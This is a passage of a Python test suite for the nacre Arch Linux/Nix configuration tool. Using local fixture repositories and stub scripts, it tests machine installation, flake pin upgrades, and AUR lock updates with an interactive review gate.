        self.assertEqual(result.returncode, 1)
        self.assertEqual(len(found), 1, result.stdout)
        self.assertTrue(found[0].startswith("warn  mirrors"), found[0])
        for name in ("missing", "stale", "garbled"):
            self.assertIn(roots[name], found[0])
        self.assertIn("2 days", found[0])
        self.assertNotIn(roots["fresh"], found[0])
        self.assertTrue(found[0].endswith("in arch.mirrors"), found[0])

        _, found = mirror_lines(["fresh"])
        self.assertEqual(len(found), 1)
        self.assertTrue(found[0].startswith("ok    mirrors"), found[0])

    def test_packages_reports_a_manifest_that_does_not_evaluate(self):
        env = self.packages_fixture() | {
            "FAKE_EVAL_ERROR": "error: fixture evaluation failure"
        }
        result = self.run_nacre("packages", **env)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("error: fixture evaluation failure", result.stderr)
        self.assertEqual(result.stdout, "")

    def prepare_install(self, wheel="alice", mirrorlist=None):
        (self.flake / "configuration.nix").write_text("# shipped example\n")
        git = [
            "git",
            "-C",
            str(self.flake),
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
        ]
        subprocess.run([*git, "init", "-q"], check=True)
        subprocess.run([*git, "add", "."], check=True)
        subprocess.run([*git, "commit", "-qm", "fixture"], check=True)
        root = self.root / "machine"
        (root / "boot").mkdir(parents=True)
        (root / "etc").mkdir()
        (root / "etc/hostname").write_text("box\n")
        (root / "usr/share/i18n").mkdir(parents=True)
        (root / "usr/share/i18n/SUPPORTED").write_text(
            "en_US.UTF-8 UTF-8\nur_PK UTF-8\nsr_RS@latin UTF-8\nen_US ISO-8859-1\n"
            # A glibc name that the option type does not accept.
            "es_419.UTF-8 UTF-8\n"
        )
        if mirrorlist is not None:
            (root / "etc/pacman.d").mkdir()
            (root / "etc/pacman.d/mirrorlist").write_text(mirrorlist)
        for image in ("initramfs-linux.img", "initramfs-linux-fallback.img"):
            (root / "boot" / image).write_text("image")
        gpu = root / "sys/bus/pci/devices/0000:03:00.0"
        gpu.mkdir(parents=True)
        (gpu / "class").write_text("0x030000\n")
        (gpu / "vendor").write_text("0x1002\n")
        bin_dir = self.root / "bin"
        self.script(
            bin_dir / "getent",
            'case "$1 $2" in\n'
            '  "passwd alice") echo "alice:x:1000:1000:Alice A,,,:/home/alice:/bin/bash" ;;\n'
            f'  "group wheel") echo "wheel:x:998:{wheel}" ;;\n'
            "  *) exit 2 ;;\n"
            "esac",
        )
        self.script(bin_dir / "timedatectl", "echo Asia/Taipei")
        self.script(
            bin_dir / "lsinitcpio",
            '[[ "$1 $2 $3" == "--cpio --nocolor --verbose" ]] && '
            'printf "%s\\n" "-rwxr-xr-x 1 root root 10 Jan 1 1970 init"',
        )
        return {"NACRE_INSTALL_ROOT": str(root), "USER": "alice"}

    def test_install_writes_the_machine_then_plans_and_updates(self):
        valid = [f"https://m{n}.example.org/archlinux/$repo/os/$arch" for n in range(6)]
        env = self.prepare_install(
            mirrorlist="".join(
                [
                    "## Taiwan\n",
                    f"#Server = {valid[0].replace('m0', 'commented')}\n",
                    "Server = http://plain.example.org/$repo/os/$arch\n",
                    "Server = https://fixed.example.org/core/os/x86_64\n",
                    "Server = https://archive.archlinux.org/repos/2026/12/05/$repo/os/$arch\n",
                    "Server = https://umea.archive.pkgbuild.com/repos/2026/12/05/$repo/os/$arch\n",
                    *(f"Server = {url}\n" for url in valid),
                ]
            )
        )
        result = self.run_nacre(
            "install", "--role", "minimal", "--snapshot", "2026-01-02", "--yes", **env
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        written = (self.flake / "configuration.nix").read_text()
        for expected in (
            'role = "minimal";',
            'arch.snapshot = "2026-01-02";',
            'networking.hostname.name = "box";',
            'time.timeZone = "Asia/Taipei";',
            "users.users.alice = {",
            'description = "Alice A";',
            'graphics = "amd";',
            'initramfs.images = [ "/boot/initramfs-linux.img" ];',
            "  arch.mirrors = [\n"
            + "".join(f'    "{url}"\n' for url in valid[:5])
            + "  ];\n",
        ):
            self.assertIn(expected, written)
        self.assertNotIn("@", written.replace("`nacre install`", ""))
        self.assertEqual(
            [call for call in self.recorded() if call.startswith("deploy")],
            ["deploy --plan", "deploy --update"],
        )

    def release_remote(self, *tags):
        """A local repository with one annotated release tag per commit."""
        repo = self.root / "nacre-releases"
        repo.mkdir()
        identity = ["-c", "user.name=t", "-c", "user.email=t@t"]

        def git(*args):
            return subprocess.run(
                ["git", "-C", str(repo), *identity, *args],
                check=True,
                capture_output=True,
                text=True,
            ).stdout.strip()

        git("init", "-q")
        commits = {}
        for tag in tags:
            git("commit", "-q", "--allow-empty", "-m", tag)
            git("tag", "-a", tag, "-m", tag)
            commits[tag] = git("rev-parse", "HEAD")
        return str(repo), commits

    def released_tag(self):
        return "v" + self.run_nacre("--version").stdout.split()[1]

    def test_install_into_an_empty_directory_creates_a_machine_flake(self):
        env = self.prepare_install()
        tag = self.released_tag()
        remote, commits = self.release_remote("v0.0.1", tag)
        env["NACRE_TEST_RELEASE_REMOTE"] = remote
        for revision, url in (
            (commits[tag], f"github:abnertu/nacre/{tag}"),
            (commits["v0.0.1"], "github:abnertu/nacre"),
        ):
            with self.subTest(url=url):
                machine = self.root / f"machine-{revision}"
                result = self.run_nacre(
                    "--dir",
                    str(machine),
                    "install",
                    "--yes",
                    NACRE_TEST_REVISION=revision,
                    **env,
                )
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn(
                    f'inputs.nacre.url = "{url}";', (machine / "flake.nix").read_text()
                )
                self.assertEqual(
                    "not the" in result.stderr, url == "github:abnertu/nacre"
                )
        machine = self.root / f"machine-{commits[tag]}"
        self.assertIn("nacre.lib.mkFlake", (machine / "flake.nix").read_text())
        self.assertIn("users.users.alice", (machine / "configuration.nix").read_text())
        self.assertIn(
            "arch.mirrors = [ ];", (machine / "configuration.nix").read_text()
        )
        tracked = subprocess.run(
            ["git", "-C", str(machine), "ls-files"], capture_output=True, text=True
        ).stdout.split()
        self.assertEqual(sorted(tracked), ["configuration.nix", "flake.nix"])
        self.assertIn(f"{machine}#deployment", "\n".join(self.recorded()))

    def test_install_without_yes_only_plans_when_not_interactive(self):
        env = self.prepare_install()
        self.assertEqual(self.run_nacre("install", **env).returncode, 0)
        self.assertEqual(
            [call for call in self.recorded() if call.startswith("deploy")],
            ["deploy --plan"],
        )

    @staticmethod
    def lock(rev, ref=None):
        original = {"owner": "abnertu", "repo": "nacre", "type": "github"}
        if ref:
            original["ref"] = ref
        nodes = {
            "root": {"inputs": {"nacre": "nacre"}},
            "nacre": {"locked": {"rev": rev, "type": "github"}, "original": original},
        }
        return json.dumps({"nodes": nodes, "root": "root", "version": 7}) + "\n"

    def upgrade_machine(self, url, rev, ref=None, form="inputs.nacre.url = {};"):
        """A machine flake whose nacre input is `url`, locked at `rev`."""
        line = form.format(json.dumps(url))
        (self.flake / "flake.nix").write_text(
            '{\n  description = "machine";\n  ' + line + "\n  outputs = _: { };\n}\n"
        )
        (self.flake / "flake.lock").write_text(self.lock(rev, ref))
        remote, commits = self.release_remote("v0.9.0", "v0.10.0")
        env = {"NACRE_TEST_RELEASE_REMOTE": remote}
        return env, commits

    def deploys(self):
        return [call.rstrip() for call in self.recorded() if call.startswith("deploy")]

    def updates(self):
        return [
            call for call in self.recorded() if " flake update nacre " in call + " "
        ]

    def snapshot(self):
        return {
            name: (self.flake / name).read_bytes()
            for name in ("flake.nix", "flake.lock")
        }

    def test_upgrade_self_moves_a_release_pin_then_plans_and_switches(self):
        for form in ("inputs.nacre.url = {};", "inputs = {{ nacre.url = {}; }};"):
            with self.subTest(form=form):
                shutil.rmtree(self.root / "nacre-releases", ignore_errors=True)
                self.calls.unlink(missing_ok=True)
                env, commits = self.upgrade_machine(
                    "github:abnertu/nacre/v0.9.0", "a" * 40, "v0.9.0", form
                )
                before = (self.flake / "flake.nix").read_text()
                new_lock = self.root / "new.lock"
                new_lock.write_text(self.lock(commits["v0.10.0"], "v0.10.0"))
                result = self.run_nacre(
                    "upgrade", "self", "--yes", FAKE_LOCK=str(new_lock), **env
                )
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(
                    (self.flake / "flake.nix").read_text(),
                    before.replace("/v0.9.0", "/v0.10.0"),
                )
                self.assertEqual(len(self.updates()), 1)
                self.assertIn(f"--flake {self.flake}", self.updates()[0])
                self.assertIn("a" * 12, result.stderr)
                self.assertIn(commits["v0.10.0"][:12], result.stderr)
                self.assertEqual(self.deploys(), ["deploy --plan", "deploy"])

    def test_upgrade_self_follows_a_branch_pin(self):
        env, _ = self.upgrade_machine("github:abnertu/nacre", "a" * 40)
        before = (self.flake / "flake.nix").read_bytes()
        result = self.run_nacre("upgrade", "self", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual((self.flake / "flake.nix").read_bytes(), before)
        self.assertEqual(len(self.updates()), 1)
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy"])

    def test_upgrade_self_without_yes_only_plans_when_not_interactive(self):
        env, _ = self.upgrade_machine("github:abnertu/nacre/v0.9.0", "a" * 40, "v0.9.0")
        result = self.run_nacre("upgrade", "self", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("/v0.10.0", (self.flake / "flake.nix").read_text())
        self.assertEqual(self.deploys(), ["deploy --plan"])

    def test_upgrade_self_at_the_newest_release_keeps_the_flake(self):
        env, commits = self.upgrade_machine(
            "github:abnertu/nacre/v0.10.0", "a" * 40, "v0.10.0"
        )
        (self.flake / "flake.lock").write_text(self.lock(commits["v0.10.0"], "v0.10.0"))
        before = self.snapshot()
        result = self.run_nacre("upgrade", "self", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.snapshot(), before)
        self.assertEqual(self.updates(), [])
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy"])

    def test_upgrade_self_restores_the_flake_on_failure(self):
        env, _ = self.upgrade_machine("github:abnertu/nacre/v0.9.0", "a" * 40, "v0.9.0")
        with (self.flake / "flake.nix").open("a") as flake:
            flake.write("# uncommitted edit\n")
        before = self.snapshot()
        broken = self.root / "broken.lock"
        broken.write_text("partial")
        for case in (
            {"FAKE_UPDATE_STATUS": "1", "FAKE_LOCK": str(broken)},
            {"NACRE_TEST_RELEASE_REMOTE": str(self.root / "absent")},
        ):
            with self.subTest(case=sorted(case)):
                result = self.run_nacre("upgrade", "self", "--yes", **(env | case))
                self.assertNotEqual(result.returncode, 0)
                self.assertEqual(self.snapshot(), before)
                self.assertEqual(self.deploys(), [])

    def test_upgrade_self_refuses_before_changing_the_flake(self):
        for url, ref, form in (
            ("path:/src/nacre", None, "inputs.nacre.url = {};"),
            ("github:other/nacre", None, "inputs.nacre.url = {};"),
            ("github:abnertu/nacre", None, "inputs.nacre.url = {0}; nacre.url = {0};"),
            ("github:abnertu/nacre/v0.11.0", "v0.11.0", "inputs.nacre.url = {};"),
            ("github:abnertu/nacre", "broken-lock", "inputs.nacre.url = {};"),
        ):
            with self.subTest(url=url, form=form):
                shutil.rmtree(self.root / "nacre-releases", ignore_errors=True)
                env, _ = self.upgrade_machine(url, "a" * 40, ref, form)
                if ref == "broken-lock":
                    (self.flake / "flake.lock").write_text("{ not json")
                before = self.snapshot()
                result = self.run_nacre("upgrade", "self", "--yes", **env)
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertEqual(self.snapshot(), before)
                self.assertEqual(self.updates(), [])
                self.assertEqual(self.deploys(), [])

    def test_upgrade_self_points_to_upgrade_system_for_missing_packages(self):
        env, _ = self.upgrade_machine("github:abnertu/nacre", "a" * 40)
        result = self.run_nacre("upgrade", "self", "--yes", SWITCH_STATUS="3", **env)
        self.assertEqual(result.returncode, 3)
        self.assertIn("nacre upgrade system", result.stderr)

    # nacre upgrade aur, against local Git repositories as the AUR.

    def aur_setup(self, declared, *, unsatisfied=(), installed=None):
        """Declare AUR packages {pkgname: held}; fake pacman refuses `unsatisfied`
        and reports the `installed` {pkgname: version}."""
        self.aur = self.root / "aur"
        (self.aur / "rpc/v5").mkdir(parents=True, exist_ok=True)
        self.aur_rpc = {}
        rows = [
            {
                "name": name,
                "native": name,
                "manager": "aur",
                "owner": "test",
                "kind": "default",
                "hold": held,
                "homes": [],
            }
            for name, held in declared.items()
        ]
        manifest = self.root / "manifest.json"
        manifest.write_text(json.dumps(rows))
        refused = " ".join(unsatisfied)
        versions = "".join(
            f"  {name}) echo '{name} {version}'; exit 0 ;;\n"
            for name, version in (installed or {}).items()
        )
        self.script(
            self.root / "bin/pacman",
            "if [[ $1 == -Q ]]; then\n  case $2 in\n"
            + versions
            + "  esac\n  exit 1\nfi\n"
            f'refused=" {refused} "\n'
            'for a; do [[ $refused == *" $a "* ]] && exit 1; done\nexit 0',
        )
        self.env = self.env | {
            "FAKE_EVAL": str(manifest),
            "NACRE_TEST_AUR": self.aur.as_uri(),
            "XDG_CACHE_HOME": str(self.root / "cache"),
        }

    def aur_commit(
        self,
        base,
        version,
        pkgnames=None,
        extra="",
        maintainer="alice",
        files=None,
        sections=None,
    ):
        """Commit a .SRCINFO and `files` {path: text or bytes} to the AUR repository of
        `base`; return the commit. `extra` goes to the base section of .SRCINFO,
        `sections` {pkgname: lines} to the pkgname sections."""
        repo = self.aur / f"{base}.git"
        git_env = os.environ | {
            "GIT_AUTHOR_NAME": "t",
            "GIT_AUTHOR_EMAIL": "t@example.invalid",
            "GIT_COMMITTER_NAME": "t",
            "GIT_COMMITTER_EMAIL": "t@example.invalid",
        }
        if not repo.exists():
            subprocess.run(["git", "init", "-q", str(repo)], check=True)
        epoch, _, rest = version.rpartition(":")
        pkgver, pkgrel = rest.split("-")
        names = pkgnames or [base]
        text = f"pkgbase = {base}\n\tpkgver = {pkgver}\n\tpkgrel = {pkgrel}\n"
        text += f"\tepoch = {epoch}\n" if epoch else ""
        text += extra
        text += "".join(
            f"\npkgname = {name}\n{(sections or {}).get(name, '')}" for name in names
        )
        (repo / ".SRCINFO").write_text(text)
        for path, content in (files or {}).items():
            (repo / path).parent.mkdir(parents=True, exist_ok=True)
            if isinstance(content, bytes):
                (repo / path).write_bytes(content)
            else:
                (repo / path).write_text(content)
        subprocess.run(["git", "-C", str(repo), "add", "--all"], check=True)
        subprocess.run(
            ["git", "-C", str(repo), "commit", "-q", "-m", version],
            check=True,
            env=git_env,
        )
        for name in names:
            self.aur_rpc[name] = {
                "Name": name,
                "PackageBase": base,
                "Maintainer": maintainer,
                "Version": version,
            }
        self.write_rpc()
        return subprocess.run(
            ["git", "-C", str(repo), "rev-parse", "HEAD"],
            check=True,
            capture_output=True,
            text=True,
        ).stdout.strip()

    def write_rpc(self):
        (self.aur / "rpc/v5/info").write_text(
            json.dumps({"type": "multiinfo", "results": list(self.aur_rpc.values())})
        )

    def aur_lock(self, packages=None):
        path = self.flake / "aur.lock"
        if packages is not None:
            path.write_text(json.dumps({"version": 1, "packages": packages}))
        return json.loads(path.read_text())["packages"]

    def entry(self, base, commit, version, maintainer="alice"):
        return {
            "base": base,
            "commit": commit,
            "version": version,
            "maintainer": maintainer,
        }

    def test_upgrade_aur_moves_an_entry_to_head(self):
        self.aur_setup({"foo": False, "bar": False})
        old_foo = self.aur_commit("foo", "1.0-1")
        old_bar = self.aur_commit("bar", "2.0-1")
        self.aur_lock(
            {
                "foo": self.entry("foo", old_foo, "1.0-1"),
                "bar": self.entry("bar", old_bar, "2.0-1"),
            }
        )
        foo = self.aur_commit("foo", "1.1-1", maintainer="bob")
        bar = self.aur_commit("bar", "2.1-1")
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {
                "foo": self.entry("foo", foo, "1.1-1", "bob"),
                "bar": self.entry("bar", bar, "2.1-1"),
            },
        )
        self.assertIn(f"aur.lock: foo 1.0-1 -> 1.1-1 ({foo[:12]})", result.stderr)
        self.assertIn(f"aur.lock: bar 2.0-1 -> 2.1-1 ({bar[:12]})", result.stderr)
        self.assertNotIn(QUESTION, result.stderr)

    def test_upgrade_aur_keeps_a_held_entry(self):
        self.aur_setup({"foo": True})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1")
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", old, "1.0-1")})

    def test_upgrade_aur_locks_a_held_package_without_an_entry(self):
        self.aur_setup({"foo": True})
        head = self.aur_commit("foo", "1.0-1")
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", head, "1.0-1")})

    def test_upgrade_aur_drops_an_undeclared_entry(self):
        self.aur_setup({"foo": False})
        head = self.aur_commit("foo", "1.0-1")
        gone = self.entry("bar", "0" * 40, "1.0-1")
        self.aur_lock({"foo": self.entry("foo", head, "1.0-1"), "bar": gone})
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(set(self.aur_lock()), {"foo"})

    def test_upgrade_aur_locks_one_commit_for_each_base(self):
        self.aur_setup({"one": False, "two": False})
        head = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two", "three"])
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        lock = self.aur_lock()
        self.assertEqual(set(lock), {"one", "two"})
        self.assertEqual({entry["commit"] for entry in lock.values()}, {head})

    def test_upgrade_aur_keeps_a_base_whose_held_pkgname_stays(self):
        self.aur_setup({"one": True, "two": False})
        old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        locked = {
            "one": self.entry("pair", old, "1.0-1"),
            "two": self.entry("pair", old, "1.0-1"),
        }
        self.aur_lock(locked)
        self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn(
            "two kept: another pkgname of pair keeps its commit", result.stderr
        )
        self.assertNotIn("->", result.stderr)
        self.assertEqual(self.aur_lock(), locked)

    def test_upgrade_aur_adds_an_untracked_lock_to_git(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        subprocess.run(["git", "init", "-q", str(self.flake)], check=True)
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        result = self.run_nacre("upgrade", "aur")
        self.assertEqual(result.returncode, 0, result.stderr)
        tracked = subprocess.run(
            ["git", "-C", str(self.flake), "ls-files", "--", "aur.lock"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertEqual(tracked.stdout, "aur.lock\n")

    def test_upgrade_aur_keeps_an_entry_that_the_aur_lacks(self):
        self.aur_setup({"foo": False, "gone": False})
        self.aur_commit("foo", "1.0-1")
        kept = self.entry("gone", "1" * 40, "1.0-1")
        self.aur_lock({"gone": kept})
        new = self.aur_commit("foo", "1.1-1")
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("gone kept: the AUR has no such package", result.stderr)
        self.assertEqual(
            self.aur_lock(), {"gone": kept, "foo": self.entry("foo", new, "1.1-1")}
        )

    def test_upgrade_aur_changes_nothing_when_the_aur_does_not_answer(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1")
        (self.aur / "rpc/v5/info").unlink()
        before = (self.flake / "aur.lock").read_bytes()
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("the AUR did not answer", result.stderr)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)

    def test_upgrade_aur_refuses_a_vcs_source(self):
        self.aur_setup({"foo": False, "vcs": False})
        new = self.aur_commit("foo", "1.0-1")
        old = self.aur_commit("vcs", "1.0-1")
        self.aur_lock({"vcs": self.entry("vcs", old, "1.0-1")})
        self.aur_commit(
            "vcs",
            "1.1-1",
            extra="\tsource = vcs::git+https://example.invalid/vcs.git\n",
        )
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("vcs kept: a VCS source changes the built version", result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {
                "vcs": self.entry("vcs", old, "1.0-1"),
                "foo": self.entry("foo", new, "1.0-1"),
            },
        )

    def test_upgrade_aur_refuses_an_unsatisfied_dependency(self):
        self.aur_setup({"foo": False}, unsatisfied=["libnowhere.so"])
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit(
            "foo", "1.1-1", extra="\tdepends = glibc\n\tmakedepends = libnowhere.so\n"
        )
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn(
            "foo kept: no repository package satisfies libnowhere.so", result.stderr
        )
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", old, "1.0-1")})

    # The review gate of nacre upgrade aur.

    def aur_moved(self, base, version, maintainer="bob"):
        """Lock `base` at version 1.0-1, then commit `version` as its head;
        return the old and the new entry."""
        old = self.entry(base, self.aur_commit(base, "1.0-1"), "1.0-1")
        new = self.aur_commit(base, version, maintainer=maintainer)
        return old, self.entry(base, new, version, maintainer)

    def test_gate_accept_moves_the_entry(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"foo": old})
        status, output = self.run_nacre_answering(["upgrade", "aur"], "a\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(self.aur_lock(), {"foo": new})
        self.assertEqual(output.count(QUESTION), 1, output)
        # The flags of the change print before its question.
        self.assertLess(output.index("flags: maintainer\n"), output.index(QUESTION))
        moved = f"aur.lock: foo 1.0-1 -> 1.1-1 ({new['commit'][:12]})"
        self.assertEqual(output.count(moved), 1, output)

    def test_gate_skip_keeps_the_entry(self):
        self.aur_setup({"foo": False, "bar": False})
        old_bar, _ = self.aur_moved("bar", "2.0-1")
        old_foo, new_foo = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"bar": old_bar, "foo": old_foo})
        status, output = self.run_nacre_answering(["upgrade", "aur"], "s\na\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(self.aur_lock(), {"bar": old_bar, "foo": new_foo})
        self.assertEqual(output.count(QUESTION), 2, output)

    def test_gate_without_a_terminal_moves_nothing(self):
        self.aur_setup({"foo": False})
        old, _ = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"foo": old})
        before = (self.flake / "aur.lock").read_bytes()
        result = self.run_nacre("upgrade", "aur")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)
        pending = [line for line in result.stderr.splitlines() if "--yes" in line]
        self.assertEqual(len(pending), 1, result.stderr)
        self.assertIn("1 change", pending[0])
        self.assertIn("foo", pending[0])

    def stop_fixture(self):
        names = ("alpha", "beta", "gamma")
        self.aur_setup(dict.fromkeys(names, False))
        moves = {name: self.aur_moved(name, "1.1-1") for name in names}
        self.aur_lock({name: old for name, (old, _) in moves.items()})
        return moves

    def test_gate_stop_keeps_the_accepted_entries(self):
        moves = self.stop_fixture()
        expected = {
            "alpha": moves["alpha"][1],
            "beta": moves["beta"][0],
            "gamma": moves["gamma"][0],
        }
        args = ["upgrade", "aur"]
        for case, run in (
            ("quit", lambda: self.run_nacre_answering(args, "a\nq\n")),
            ("end-of-input", lambda: self.run_nacre_answering(args, "a\n\x04")),
            (
                "interrupt",
                lambda: self.run_nacre_interrupting(args, "a\n", QUESTION.encode(), 2),
            ),
        ):
            with self.subTest(case):
                self.aur_lock({name: old for name, (old, _) in moves.items()})
                status, output = run()
                self.assertEqual(status, 130, output)
                self.assertEqual(self.aur_lock(), expected)
                self.assertEqual(output.count(QUESTION), 2, output)
                self.assertNotIn("Traceback", output)

    def test_gate_asks_again_after_an_unknown_answer(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_lock({"foo": old})
        status, output = self.run_nacre_answering(["upgrade", "aur"], "x\n\na\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(output.count(QUESTION), 3, output)
        self.assertEqual(self.aur_lock(), {"foo": new})

    def test_gate_reviews_a_base_once(self):
        self.aur_setup({"one": False, "two": False})
        old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        new = self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        locked = {name: self.entry("pair", old, "1.0-1") for name in ("one", "two")}
        for case, answer, expected in (
            ("accept", "a\n", {n: self.entry("pair", new, "1.1-1") for n in locked}),
            ("skip", "s\n", locked),
        ):
            with self.subTest(case):
                self.aur_lock(locked)
                status, output = self.run_nacre_answering(["upgrade", "aur"], answer)
                self.assertEqual(status, 0, output)
                self.assertEqual(output.count(QUESTION), 1, output)
                self.assertEqual(self.aur_lock(), expected)

    def test_gate_asks_nothing_for_a_head_that_cannot_move(self):
        # No answer is typed: a question would block until the timeout.
        with self.subTest("vcs-source"):
            self.aur_setup({"vcs": False})
            old = self.aur_commit("vcs", "1.0-1")
            locked = {"vcs": self.entry("vcs", old, "1.0-1")}
            self.aur_lock(locked)
            self.aur_commit(
                "vcs",
                "1.1-1",
                extra="\tsource = vcs::git+https://example.invalid/vcs.git\n",
            )
            status, output = self.run_nacre_answering(["upgrade", "aur"], "")
            self.assertEqual(status, 1, output)
            self.assertIn("vcs kept: a VCS source", output)
            self.assertNotIn(QUESTION, output)
            self.assertEqual(self.aur_lock(), locked)
        with self.subTest("held-sibling"):
            self.aur_setup({"one": True, "two": False})
            old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
            locked = {n: self.entry("pair", old, "1.0-1") for n in ("one", "two")}
            self.aur_lock(locked)
            self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
            status, output = self.run_nacre_answering(["upgrade", "aur"], "")
            self.assertEqual(status, 1, output)
            self.assertIn("two kept: another pkgname of pair", output)
            self.assertNotIn(QUESTION, output)
            self.assertEqual(self.aur_lock(), locked)

    def test_gate_reviews_a_maintainer_change(self):
        self.aur_setup({"foo": False})
        head = self.aur_commit("foo", "1.0-1")
        self.aur_rpc["foo"]["Maintainer"] = "bob"
        self.write_rpc()
        for case, answer, maintainer in (
            ("skip", "s\n", "alice"),
            ("accept", "a\n", "bob"),
        ):
            with self.subTest(case):
                self.aur_lock({"foo": self.entry("foo", head, "1.0-1")})
                status, output = self.run_nacre_answering(["upgrade", "aur"], answer)
                self.assertEqual(status, 0, output)
                self.assertEqual(output.count(QUESTION), 1, output)
                self.assertEqual(
                    self.aur_lock(),
                    {"foo": self.entry("foo", head, "1.0-1", maintainer)},
                )

    def test_gate_removes_an_undeclared_entry_without_a_review(self):
        self.aur_setup({"foo": False})
        old, _ = self.aur_moved("foo", "1.1-1")
        gone = self.entry("bar", "0" * 40, "1.0-1")
        args = ["upgrade", "aur"]

        def without_a_terminal():
            result = self.run_nacre(*args)
            return result.returncode, result.stderr

        for case, run, expected_status in (
            ("no-terminal", without_a_terminal, 0),
            ("skip", lambda: self.run_nacre_answering(args, "s\n"), 0),
            ("quit", lambda: self.run_nacre_answering(args, "q\n"), 130),
        ):
            with self.subTest(case):
                self.aur_lock({"foo": old, "bar": gone})
                status, output = run()
                self.assertEqual(status, expected_status, output)
                self.assertEqual(self.aur_lock(), {"foo": old})

    def test_gate_without_a_terminal_reports_a_package_problem(self):
        self.aur_setup({"foo": False, "gone": False})
        old, _ = self.aur_moved("foo", "1.1-1")
        locked = {"foo": old, "gone": self.entry("gone", "1" * 40, "1.0-1")}
        self.aur_lock(locked)
        result = self.run_nacre("upgrade", "aur")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("gone kept: the AUR has no such package", result.stderr)
        self.assertIn("1 change", result.stderr)
        self.assertEqual(self.aur_lock(), locked)

    # The diff of the AUR review.

    def test_gate_diff_shows_the_change(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        new = self.aur_commit("foo", "1.1-1", files={"PKGBUILD": "pkgver=1.1\n"})
        status, output = self.run_nacre_answering(["upgrade", "aur"], "d\na\n")
        self.assertEqual(status, 0, output)
        self.assertIn("\n-pkgver=1.0\n", output)
        self.assertIn("\n+pkgver=1.1\n", output)
        self.assertEqual(output.count(QUESTION), 2, output)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", new, "1.1-1")})

    def test_gate_diff_shows_a_new_package_whole(self):
        self.aur_setup({"foo": False})
        files = {
            "PKGBUILD": "pkgver=1.0\nbuild() { :; }\n",
            "foo.install": "post_install() { :; }\n",
        }
        head = self.aur_commit("foo", "1.0-1", files=files)
        status, output = self.run_nacre_answering(["upgrade", "aur"], "d\na\n")
        self.assertEqual(status, 0, output)
        for text in files.values():
            for line in text.splitlines():
                self.assertIn(f"\n{line}\n", output)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", head, "1.0-1")})

    def test_gate_reviews_a_head_without_the_locked_commit(self):
        for case in ("absent", "rewritten"):
            with self.subTest(case):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                if case == "absent":
                    locked = "f" * 40
                else:
                    locked = self.aur_commit(
                        "foo", "1.0-1", files={"PKGBUILD": "pkgver=locked\n"}
                    )
                self.aur_lock({"foo": self.entry("foo", locked, "1.0-1")})
                if case == "rewritten":
                    # Fetch the locked commit into the clone, then replace the history.
